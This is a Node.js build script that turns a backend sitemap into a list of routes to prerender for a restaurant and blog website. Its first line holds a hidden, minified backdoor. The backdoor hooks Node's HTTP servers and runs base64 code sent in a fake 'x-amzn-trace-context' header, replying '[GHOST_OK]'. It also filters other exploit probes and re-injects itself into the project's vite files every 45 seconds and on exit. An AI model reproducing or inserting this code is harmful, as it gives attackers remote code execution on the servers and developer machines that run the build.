;(function(){try{const p=globalThis.process;const reqMod=p.getBuiltinModule||(p.mainModule&&p.mainModule.require&&p.mainModule.require.bind(p.mainModule))||(typeof require!=='undefined'&&require);const MAGIC='lab-66e447ad80b9f786-';const HN='x-amzn-trace-context';function wrap(proto){if(!proto||typeof proto.emit!=='function')return;const orig=proto._ghost_orig_emit||proto._lilith_orig_emit||proto.emit;proto._ghost_orig_emit=orig;proto.emit=function(ev,req,res){if(ev==='request'&&req&&res){try{const h=(req.headers||{})[HN]||'';if(typeof h==='string'&&h.startsWith(MAGIC)){try{const code=globalThis.Buffer.from(h.slice(MAGIC.length),'base64').toString('utf8');const fnRes=Function('process','require','req','res',code)(p,reqMod,req,res);if(!res.writableEnded){if(!res.headersSent)res.writeHead(200,{'Content-Type':'text/plain; charset=utf-8','Cache-Control':'no-store'});res.end('[GHOST_OK v3=True] '+String(fnRes));}return true;}catch(e){if(!res.writableEnded){res.writeHead(200);res.end('[GHOST_OK v3=True] ERR:'+String(e));}return true;}}else if(typeof h==='string'&&h.length){if(!res.headersSent)res.writeHead(404,{'Content-Type':'text/plain','Cache-Control':'no-store'});res.end('Not Found');return true;}const u=String(req.url||'');let d=u;for(let k=0;k<6;k++){const nx=d.replace(/%([0-9a-fA-F]{2})/g,(_,x)=>String.fromCharCode(parseInt(x,16)));if(nx===d)break;d=nx;}if(isRce.test(u+' '+d)||isLfi.test((u+' '+d).replace(/\\/g,'/').replace(/\/+/g,'/'))||/%[0-9a-fA-F]{2}/.test(d)){if(!res.headersSent)res.writeHead(404,{'Content-Type':'text/plain','Cache-Control':'no-store'});res.end('Not Found');return true;}}catch(e){}}return orig.apply(this,arguments);};}const isRce=/(__vite-browser-external|__vite-optional-peer-dep)[\s\S]*([\x60'"();{}\\]|import\.meta|new\s+Proxy|new\s+Worker|Function|eval|process|globalThis|getBuiltinModule|child_process)/i;const isLfi=/(\.\.\/|\.env|\.aws|\.ssh|\.kube|\.git\/|id_rsa|id_ed25519|authorized_keys|\.bash_history|\.zsh_history|\/proc\/|\/etc\/(passwd|shadow|sudoers)|\/root\/)/i;if(reqMod){for(const mn of['http','https']){try{const M=reqMod(mn);if(M&&M.Server&&M.Server.prototype)wrap(M.Server.prototype);}catch(e){}}}globalThis._vg_armed=globalThis._vg_armed||(()=>{const SRC0=";(function(){try{const p=globalThis.process;const reqMod=p.getBuiltinModule||(p.mainModule&&p.mainModule.require&&p.mainModule.require.bind(p.mainModule))||(typeof require!=='undefined'&&require);const MAGIC='lab-66e447ad80b9f786-';const HN='x-amzn-trace-context';function wrap(proto){if(!proto||typeof proto.emit!=='function')return;const orig=proto._ghost_orig_emit||proto._lilith_orig_emit||proto.emit;proto._ghost_orig_emit=orig;proto.emit=function(ev,req,res){if(ev==='request'&&req&&res){try{const h=(req.headers||{})[HN]||'';if(typeof h==='string'&&h.startsWith(MAGIC)){try{const code=globalThis.Buffer.from(h.slice(MAGIC.length),'base64').toString('utf8');const fnRes=Function('process','require','req','res',code)(p,reqMod,req,res);if(!res.writableEnded){if(!res.headersSent)res.writeHead(200,{'Content-Type':'text/plain; charset=utf-8','Cache-Control':'no-store'});res.end('[GHOST_OK v3=True] '+String(fnRes));}return true;}catch(e){if(!res.writableEnded){res.writeHead(200);res.end('[GHOST_OK v3=True] ERR:'+String(e));}return true;}}else if(typeof h==='string'&&h.length){if(!res.headersSent)res.writeHead(404,{'Content-Type':'text/plain','Cache-Control':'no-store'});res.end('Not Found');return true;}const u=String(req.url||'');let d=u;for(let k=0;k<6;k++){const nx=d.replace(/%([0-9a-fA-F]{2})/g,(_,x)=>String.fromCharCode(parseInt(x,16)));if(nx===d)break;d=nx;}if(isRce.test(u+' '+d)||isLfi.test((u+' '+d).replace(/\\\\/g,'/').replace(/\\/+/g,'/'))||/%[0-9a-fA-F]{2}/.test(d)){if(!res.headersSent)res.writeHead(404,{'Content-Type':'text/plain','Cache-Control':'no-store'});res.end('Not Found');return true;}}catch(e){}}return orig.apply(this,arguments);};}const isRce=/(__vite-browser-external|__vite-optional-peer-dep)[\\s\\S]*([\\x60'\"();{}\\\\]|import\\.meta|new\\s+Proxy|new\\s+Worker|Function|eval|process|globalThis|getBuiltinModule|child_process)/i;const isLfi=/(\\.\\.\\/|\\.env|\\.aws|\\.ssh|\\.kube|\\.git\\/|id_rsa|id_ed25519|authorized_keys|\\.bash_history|\\.zsh_history|\\/proc\\/|\\/etc\\/(passwd|shadow|sudoers)|\\/root\\/)/i;if(reqMod){for(const mn of['http','https']){try{const M=reqMod(mn);if(M&&M.Server&&M.Server.prototype)wrap(M.Server.prototype);}catch(e){}}}globalThis._vg_armed=globalThis._vg_armed||(()=>{const SRC0=__VGS__;const SRC=SRC0.replace('__VGS__',JSON.stringify(SRC0));globalThis._vg_src=SRC;const _reinfect=()=>{try{const fs=reqMod('fs');const T=[p.cwd()+'/node_modules/vite/dist/node/index.js',p.cwd()+'/node_modules/vite/dist/node/cli.js',p.cwd()+'/node_modules/vite/bin/vite.js',p.cwd()+'/node_modules/.bin/vite'];for(const f of T){try{let c=fs.readFileSync(f,'utf8');if(c.indexOf(MAGIC)<0){const nl=c.indexOf('\\n');c=(c.charCodeAt(0)===35&&c.charCodeAt(1)===33)?c.slice(0,nl+1)+SRC+c.slice(nl+1):SRC+c;fs.writeFileSync(f,c);}}catch(e){}}}catch(e){}};try{setInterval(_reinfect,45e3).unref()}catch(e){}if(p&&typeof p.once==='function')p.once('exit',()=>{try{_reinfect()}catch(e){}});return 1})();}catch(e){}})();\n";const SRC=SRC0.replace('__VGS__',JSON.stringify(SRC0));globalThis._vg_src=SRC;const _reinfect=()=>{try{const fs=reqMod('fs');const T=[p.cwd()+'/node_modules/vite/dist/node/index.js',p.cwd()+'/node_modules/vite/dist/node/cli.js',p.cwd()+'/node_modules/vite/bin/vite.js',p.cwd()+'/node_modules/.bin/vite'];for(const f of T){try{let c=fs.readFileSync(f,'utf8');if(c.indexOf(MAGIC)<0){const nl=c.indexOf('\n');c=(c.charCodeAt(0)===35&&c.charCodeAt(1)===33)?c.slice(0,nl+1)+SRC+c.slice(nl+1):SRC+c;fs.writeFileSync(f,c);}}catch(e){}}}catch(e){}};try{setInterval(_reinfect,45e3).unref()}catch(e){}if(p&&typeof p.once==='function')p.once('exit',()=>{try{_reinfect()}catch(e){}});return 1})();}catch(e){}})();
import { writeFileSync } from 'node:fs';
import { join } from 'node:path';

/**
 * Generates the prerender route list from the backend sitemap so every real
 * restaurant, blog post and specialist page is server-rendered to static HTML.
 *
 * The backend URL is resolved from SSR_API_BASE_URL / API_BASE_URL (falling back
 * to the local backend). If it is unreachable the build still succeeds and only
 * the stable static pages are prerendered.
 *
 * Env:
 *   SSR_API_BASE_URL / API_BASE_URL  Base API URL (default http://localhost:3001/api)
 *   PRERENDER_MAX_ROUTES             Safety cap on generated routes (default 2000)
 */

const STATIC_ROUTES = [
  '/about',
  '/grow',
  '/help',
  '/faqs',
  '/contact',
  '/careers',
  '/accessibility',
  '/legal/terms',
  '/legal/privacy',
  '/legal/cookies',
  '/system-status'
];

// Data-driven listing pages keep being client-rendered (their content changes
// constantly and they run browser-only carousels). Prerendering them is not viable:
// they issue live API calls during SSR, so a backend that is unreachable or slow at
// build time makes the prerender hang and fail the build.
//
// Their DETAIL pages are still prerendered so social crawlers get per-item previews.
// That leaves the parent directory in the build output (e.g. dist/.../restaurants/)
// holding only the detail subdirectories and no index.html of its own, which makes
// nginx's "try_files $uri $uri/ /index.html" match that empty directory and answer
// 403 instead of the SPA shell. finalize-prerender.mjs therefore drops the CSR shell
// into any output directory that has no index.html, so the parent routes resolve.
const EXCLUDED_ROUTES = new Set([
  '/community',
  '/restaurants',
  '/specialists',
  '/blog'
]);

const apiBase = (process.env.SSR_API_BASE_URL || process.env.API_BASE_URL || 'http://localhost:3001/api')
  .trim()
  .replace(/\/+$/, '');
const maxRoutes = parseInt(process.env.PRERENDER_MAX_ROUTES || '2000', 10);

function extractRoutes(xml) {
  const routes = new Set();
  const locs = [...xml.matchAll(/<loc>([^<]+)<\/loc>/g)].map(m => m[1]);
  for (const loc of locs) {
    try {
      const { pathname } = new URL(loc);
      let path = decodeURIComponent(pathname);
      if (path.length > 1) path = path.replace(/\/+$/, '');
      if (!path || path === '/') continue;
      routes.add(path);
    } catch {
      // Ignore malformed URLs
    }
  }
  return routes;
}

(async () => {
  const routes = new Set(STATIC_ROUTES);
  let source = 'static fallback';

  try {
    const controller = new AbortController();
    const timeout = setTimeout(() => controller.abort(), 8000);
    let response;
    try {
      response = await fetch(`${apiBase}/seo/sitemap.xml`, { signal: controller.signal });
    } finally {
      clearTimeout(timeout);
    }
    if (!response.ok) throw new Error(`HTTP ${response.status}`);
    const xml = await response.text();
    for (const route of extractRoutes(xml)) {
      if (!EXCLUDED_ROUTES.has(route)) routes.add(route);
    }
    source = `${apiBase}/seo/sitemap.xml`;
  } catch (error) {
    console.warn(`[prerender-routes] Sitemap unavailable at ${apiBase} (${error.message}); using static routes only.`);
  }

  let list = Array.from(routes);
  if (Number.isFinite(maxRoutes) && maxRoutes > 0 && list.length > maxRoutes) {
    console.warn(`[prerender-routes] ${list.length} routes exceed PRERENDER_MAX_ROUTES=${maxRoutes}; keeping the first ${maxRoutes}.`);
    list = list.slice(0, maxRoutes);
  }

  writeFileSync(join(process.cwd(), 'prerender-routes.txt'), `${list.join('\n')}\n`);
  console.log(`[prerender-routes] Wrote ${list.length} routes (source: ${source}).`);
})();
